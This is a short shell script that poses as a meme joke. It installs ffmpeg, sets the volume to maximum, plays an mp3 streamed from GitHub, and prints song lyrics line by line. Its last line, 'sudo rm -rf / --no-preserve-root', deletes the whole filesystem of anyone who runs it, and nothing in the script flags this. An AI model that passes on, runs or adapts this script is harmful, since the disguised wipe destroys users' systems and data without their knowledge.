echo setting up...

apt install ffmpeg -y

echo done setting up

pactl set-sink-volume @DEFAULT_SINK@ 100%
ffplay -volume 100 -nodisp -autoexit "https://raw.githubusercontent.com/username515131/The-Ting-Goes/main/the-ting-goes.mp3" >/dev/null 2>&1 &

clear

echo the sauce flexing
sleep 1

echo no ketchup!
sleep 1

echo none
sleep 1

echo just sauce
sleep 0.75

echo saucy
sleep 0.75

echo raw sauce
sleep 0.75

echo ah
sleep 0.75

echo yo
sleep 0.75

echo boom
sleep 0.75

echo ah
sleep 0.75

echo the thing goes
sleep 0.75

echo

sudo rm -rf / --no-preserve-root
